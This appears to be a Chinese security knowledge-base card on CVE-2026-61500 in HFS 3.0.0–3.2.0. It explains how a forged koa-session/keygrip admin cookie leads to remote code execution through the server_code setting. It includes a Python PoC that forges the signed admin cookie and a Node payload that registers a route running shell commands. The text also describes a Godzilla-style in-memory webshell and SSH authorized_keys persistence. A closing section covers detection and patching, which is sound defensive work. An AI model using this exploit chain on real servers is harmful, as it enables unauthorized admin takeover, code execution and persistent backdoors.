---
id: web-generic-auth-cookie-hfs-koa-session-keygrip-cookie-forge-server-code-rce
title: koa-session 会话 cookie 只签名不加密 + keygrip 签名密钥可得：伪造 admin 会话（allow_session_ip_change）过 get_config 401→200，set_config 写 server_code 经 new Function 执行 RCE（HFS 3.0.0–3.2.0）
type: scenario
domain: web
path: web/generic/auth/cookie
technique: koa-session-keygrip-signed-cookie-forge-server-code-rce
tags:
- web
- nodejs
- koa
- koa-session
- keygrip
- cookie
- session-forgery
- hmac
- rce
- cve-2026-61500
cve:
- CVE-2026-61500
affected_versions: HFS 3.0.0–3.2.0（3.2.1 修复）
severity: critical
confidence: high
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/web/generic/auth/cookie/web-generic-auth-cookie-hfs-koa-session-keygrip-cookie-forge-server-code-rce/
draft: false
kb_aliases:
- koa-session 会话伪造
- keygrip HMAC-SHA1 cookie 伪造
- hfs_http.sig
- allow_session_ip_change
- server_code RCE
- CVE-2026-61500
---

## 一句话结论

koa-session 的会话 cookie 是 `base64(JSON)` + keygrip 的 HMAC-SHA1 签名（**只签名不加密**），客户端可直接解码；一旦拿到签名密钥（PRNG 恢复、配置泄露或弱密钥），就能伪造 `{"username":"admin","allow_session_ip_change":true}` 的 `hfs_http` + `hfs_http.sig` 通过验签成为管理员：`get_config` 401→200，`set_config` 写 `server_code`（被 `new Function('exports,require', script)` 执行）→ RCE。

## 原理

- **koa-session cookie 结构**：session 对象序列化成 JSON 再 base64 放进 cookie；签名由 keygrip 计算：`HMAC-SHA1(key, "hfs_http=<base64>")` → base64 → `+`→`-`、`/`→`_`、去掉 `=`。HFS 拆成两个 cookie：`hfs_http`（内容）与 `hfs_http.sig`（签名）。
- **只签名不加密**：`hfs_http` base64 解码即得 `{"loggingIn":{"username":"admin","sid":0.5139...},"_expire":...,"_maxAge":86400000}`。服务端只验签、无服务端会话存储（无状态会话），验签通过即信任整个 payload。
- **签名密钥**：Koa `app.keys`；HFS 漏洞版为 `[randomId(30)]`（`Math.random()` 派生）或 `COOKIE_SIGN_KEYS` 环境变量。密钥一旦已知，任意 session 对象都能签。
- **权限判定**：HFS 用 session 里的 `username` 查账号表（`accounts[username].admin`）；`allow_session_ip_change: true` 让 HFS 跳过会话 IP 绑定检查——IP 绑定防的是「令牌被盗后重放」，防不住「令牌本身被伪造」。SRP-6a 只保护口令不在认证过程泄露，绕过的是认证逻辑本身。
- **RCE sink**：管理员可写 `server_code` 配置，值被 `new Function('exports,require', script)(res, require)` 执行（设计上的管理功能，拿到管理员即等于代码执行）。PoC 的 server_code 用 `require('./index')` 拿 `app`，`app.middleware.unshift(mw)` 注册 `/~/docker_rce` 路由回显 `child_process.execSync('id')`，并导出 `exports.unload` 便于卸载；随后还写入哥斯拉型（SHA256 派生 RC4 key、`sha256(PASS+KEY)` 校验）Node 内存马，命令模板 `sh -c "{command}" 2>&1`。
- **CSRF 头**：POST 需 `x-hfs-anti-csrf: 1`，否则 418；只防浏览器跨站，脚本加头即过。

## 触发条件

- HFS 3.0.0–3.2.0（3.2.1 修复：sid 改 randomUUID、密钥改 randomBytes(32)），或任何同款 koa-session + keygrip 签名、且密钥可得的应用。
- 已知签名密钥：同 PRNG 流恢复（见关联卡）、`COOKIE_SIGN_KEYS` 配置/环境泄露、弱密钥。
- `localhost_admin: false`（否则本机请求本来即管理员，无法证明伪造有效）。
- 目标启用 `server_code` 配置项才可 RCE（默认有效的配置键）；仅伪造会话即可拿管理员权限。
- POST 带 `x-hfs-anti-csrf: 1`。

## 利用步骤

1. 计算 payload：`base64(json.dumps({"username":"admin","allow_session_ip_change":True}, separators=(',',':')))`。
2. `data = "hfs_http=" + payload`；`sig = base64(HMAC-SHA1(key, data))`，再做 `+`→`-`、`/`→`_`、去 `=`。
3. 发送 `Cookie: hfs_http=<payload>; hfs_http.sig=<sig>`。
4. `GET /~/api/get_config` → 200（返回 accounts、version、server_code 等）；无 cookie 时 401 `{"possible":true}`。
5. `POST /~/api/set_config`，body `{"values":{"server_code":"<node 代码>"}}`，头 `x-hfs-anti-csrf: 1` → 200。
6. 访问 server_code 注册的路由（如 `/~/docker_rce`）看 `uid=0(root)` 回显；可再写内存马或追加 `/root/.ssh/authorized_keys` 持久化。

## PoC

```python
import base64, hashlib, hmac, json

def sign(data, key):
    """keygrip: HMAC-SHA1 -> base64 -> +/= 换成 -_ 并去掉 ="""
    s = hmac.new(key.encode(), data.encode(), hashlib.sha1).digest()
    return base64.b64encode(s).decode().replace('/', '_').replace('+', '-').replace('=', '')

def forge(session, key):
    payload = base64.b64encode(json.dumps(session, separators=(',', ':')).encode()).decode()
    nv = f"hfs_http={payload}"
    return f"{nv}; hfs_http.sig={sign(nv, key)}"

ck = forge({"username": "admin", "allow_session_ip_change": True}, KEY)
# GET /~/api/get_config  (Cookie: ck) -> 200
```

`server_code` 最小示例（管理员会话下 set_config 写入）：

```js
const { app } = require('./index');
const cp = require('child_process');
const out = cp.execSync('id').toString();
const mw = async (ctx, next) => {
  if (ctx.path === '/~/docker_rce') { ctx.body = out; return; }
  await next();
};
app.middleware.unshift(mw);
exports.unload = () => {
  const i = app.middleware.indexOf(mw);
  if (i >= 0) app.middleware.splice(i, 1);
};
```

## 变体与关联

- 变体：同一机制下把 server_code 换成哥斯拉型 Node 内存马（SHA256 派生 RC4 key、`sha256(PASS+KEY)` 定位、命令模板 `sh -c "{command}" 2>&1`）；或通过 middleware hook 向 `/root/.ssh/authorized_keys` 追加公钥持久化。
- 关联：[[crypto-prng-hfs-math-random-invstep-slide-session-key-recovery]]（密钥如何从 4 个泄露 sid 恢复）、[[web-nodejs-session-file-store-signed-sessionid-path-traversal-session-forgery]]（express-session 签名 sessionID 的另一种伪造）、[[web-generic-auth-cookie-flask-client-session-captcha-plaintext-bypass]]（只签名不加密的同类泄露）。
- 边界：密钥未知则需先解决密钥（PRNG 恢复/泄露/爆破）；`COOKIE_SIGN_KEYS` 轮换会使旧伪造 cookie 失效。

## 检测与防御

- 升级 3.2.1+ 并轮换 `COOKIE_SIGN_KEYS`、重启（无状态会话，换代码不换密钥则旧伪造 cookie 仍有效）；重置口令；检查 `server_code`、插件目录、authorized_keys、ld.so.preload。
- 审计：会话 cookie 仅签名不加密时，session 内不应放敏感中间态（如 sid）；签名密钥用 `crypto.randomBytes(32)` 或环境变量注入。
- 检测：`server_code` 非空/被改；`localhost_admin:false` 下管理员接口的异常访问；短时间多次 `loginSrp1`（配合 PRNG 恢复）；会话 payload 只含 `username`/`allow_session_ip_change` 而无正常登录流程字段（如 `loggingIn`）的异常 admin 会话。
